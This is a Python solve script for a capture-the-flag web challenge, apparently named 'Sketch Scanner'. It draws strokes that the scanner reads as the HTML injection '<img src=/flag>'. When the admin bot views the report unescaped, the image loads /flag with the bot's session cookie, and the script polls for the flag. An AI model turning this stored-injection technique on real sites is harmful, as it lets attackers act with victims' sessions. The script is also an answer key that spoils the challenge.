#!/usr/bin/env python3
"""Solve for Sketch Scanner.

We never render the payload with a mouse: we ask the scanner for its own
alphabet (GET /font) and emit ink points that rasterise exactly onto each
glyph, so the scanner "reads" our drawing as a chosen string of markup.

The string is a short HTML injection, `<img src=/flag>`. The Captain's console
(/review/<id>) drops the scanned report into the page unescaped, so when the
Captain's bot opens it the image loads /flag *with the Captain's session
cookie*. /flag only reveals the flag for the Captain, and it then shows up on
our own report page.

Usage: python solve.py https://sketch-scanner-xxxx.inst.<domain>
"""
import re
import sys
import time

import requests

# Canvas geometry, straight from static/app.js.
COLS, CELL_W, HEIGHT = 48, 40, 80
GRID_W, GRID_H = 5, 7

PAYLOAD = "<img src=/flag>"


def build_strokes(font):
    """One ink point per set pixel, placed at the centre of its 5x7 subcell."""
    strokes = []
    for i, ch in enumerate(PAYLOAD):
        if ch == " ":
            continue  # blank cell -> space
        for r, row in enumerate(font[ch]):
            for c, px in enumerate(row):
                if px == "#":
                    x = i * CELL_W + (c + 0.5) / GRID_W * CELL_W
                    y = (r + 0.5) / GRID_H * HEIGHT
                    strokes.append([[x, y]])
    return strokes


def main(base):
    base = base.rstrip("/")
    s = requests.Session()

    font = s.get(f"{base}/font", timeout=15).json()["font"]
    body = {"strokes": build_strokes(font), "cols": COLS, "cellW": CELL_W, "height": HEIGHT}
    r = s.post(f"{base}/report", json=body, timeout=15).json()
    print("[*] scanner read:", repr(r["caption"]))
    assert r["caption"] == PAYLOAD, "scanner misread the sketch"
    rid = r["id"]
    print("[*] filed report #%s; waiting for the Captain to review..." % rid)

    for _ in range(30):
        time.sleep(1)
        html = s.get(f"{base}/report/{rid}", timeout=15).text
        m = re.search(r"zeroday\{[^}]*\}", html)
        if m:
            print("[+] FLAG:", m.group(0))
            return 0
    print("[-] flag not revealed yet; is the bot running?")
    return 1


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("usage: python solve.py <instance-url>")
        sys.exit(2)
    sys.exit(main(sys.argv[1]))
